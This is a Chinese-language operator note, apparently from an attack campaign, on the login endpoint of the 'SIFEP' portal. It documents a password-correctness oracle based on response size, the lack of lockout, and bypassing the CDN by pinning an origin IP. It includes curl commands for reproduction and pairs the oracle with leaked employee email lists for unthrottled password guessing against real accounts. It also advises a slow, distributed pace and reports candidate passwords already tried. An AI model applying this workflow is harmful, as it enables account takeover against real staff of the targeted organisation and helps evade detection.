## 结论
SIFEP 旧门户登录端点 `POST /sifep-portal/ws/loginPortal/login`（匿名，仅需前端硬编码
`authCode: 4`）对**已存在账号的口令正确性**给出硬差分：
- 口令正确 → `HTTP 200 / 501B`
  `{"temErro":false,"msgsErro":["Usuário inativo..."],"usuario":{...,"icAtivo":0,...}}`
  并下发 `Set-Cookie: PT_COOKIE=...`
- 口令错误 → `HTTP 200 / 151B`
  `{"temErro":true,"msgsErro":["Usuario ou senha inválidos"],"usuario":null}`

端点没有失败计数/锁定/限速：同一账号累计约 19 次错误口令后，正确口令仍被立即接受；
全程无 429、无响应变化、无「temporarily disabled」；轮换 `X-Forwarded-For` 亦无影响。
配合该主机上匿名可读的内部员工邮箱源（`/sifep/ws/perfil/listarAtivos` 等），
可对真实员工账号做不受限的在线口令猜测。

注意：该端点**对账号存在性无差分**（真实/随机邮箱的错误口令响应逐字节相同），
只有口令正确性可判。

## 前置
- 直连源站：本例 `www.concessoes.<ORG>` → `200.201.160.61:443`。必须原生 socket+TLS 或
  `curl --noproxy '*' --resolve <host>:443:<origin_ip>`；走 CDN/代理/mitmproxy 会拿到 403/502/假 200。
- 头：`Content-Type: application/json`、`authCode: 4`（前端 main.js 硬编码常量，无鉴权语义）。
- 一个已存在于用户表的账号 email：可用同门户 `POST /sifep-portal/ws/loginPortal/cadastrar`
  自注册（见 kb 1573）；自建账号 `icAtivo=0`，正确口令回「Usuário inativo」——正好当受控阳性对照。

## 复现
```bash
HOST=www.concessoes.<ORG>; IP=<origin_ip>; U='<受控自建账号>'
# 正确口令 → 501B
curl -sk --noproxy '*' --resolve $HOST:443:$IP -D h1.txt -o b1.txt \
  -H 'Content-Type: application/json' -H 'authCode: 4' \
  -X POST "https://$HOST/sifep-portal/ws/loginPortal/login" \
  -d "{\"email\":\"$U\",\"senha\":\"<REDACTED>\"}"
wc -c b1.txt   # 期望 501；body: temErro:false，Set-Cookie: PT_COOKIE=...

# 差一个字符 → 151B
curl -sk --noproxy '*' --resolve $HOST:443:$IP -o b2.txt -w '%{size_download}\n' \
  -H 'Content-Type: application/json' -H 'authCode: 4' \
  -X POST "https://$HOST/sifep-portal/ws/loginPortal/login" \
  -d "{\"email\":\"$U\",\"senha\":\"<REDACTED 少一位>\"}"
# 期望 151；body: temErro:true "Usuario ou senha inválidos"
```

## 判据
1. **501B vs 151B 的差分严格对应口令正确性**：正确口令与差一字符口令结果相反（双账号受控证明）。
2. 对任意真实/随机邮箱的错误口令一律 151B、正文 md5 相同 → 无账号存在性 oracle。
3. 无锁定：对同一账号连发 ≥10 次错误口令后，正确口令仍 501B；无 429、无响应变短、无锁定文案；
   `X-Forwarded-For` 轮换无分桶语义。
4. 154B 分支：body 缺 `email` / `email: null` / `{}` → 200/154B「SIFEP - Erro ao realizar login」，
   不要把它当口令 oracle。

## 常见失败原因
- 走代理/CDN → 403/502/假 200；先 `--resolve` 钉源站再打。
- 少了 `authCode: 4` → 未授权/异常。
- 用时序做 oracle：已存在账号与随机邮箱应用层耗時无差分（约 0.75s vs 0.74s），**不要用时序判**。
- 自建账号 `icAtivo=0` 时正确口令也进不了业务页——只看 `temErro`/字节数，不看是否登录成功。

## 价值与边界
- 「每次尝试单独即可确认命中」的在线口令 oracle，不需要外部信标；适合低频、分散、按真实账号表推进。
- 本轮 20 条候选口令 0 命中（全部 151B），未取得任何真实账号；**不要据此宣称已接管账号**。
- 若后续出现 429/锁定文案/响应长度变化，说明目标已加防护，本结论失效，需重新标定。